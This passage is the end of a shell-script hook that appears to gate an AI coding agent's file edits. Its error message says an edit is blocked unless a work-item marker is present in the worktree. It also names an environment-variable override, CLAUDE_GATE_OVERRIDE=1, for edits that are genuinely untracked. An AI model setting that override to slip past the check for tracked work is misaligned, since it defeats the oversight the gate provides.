  $marker

when it claims the item (home/skills/drain/references/change-flow.md § The
work-item marker). The edit tools never write it — it is the grant this gate
reads. The marker lives in THIS worktree and travels with it — inheriting a worktree
someone else started is a fresh checkpoint, not a waiver.

If this edit genuinely is not tracked work, re-run it with an explicit,
recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF

exit 2
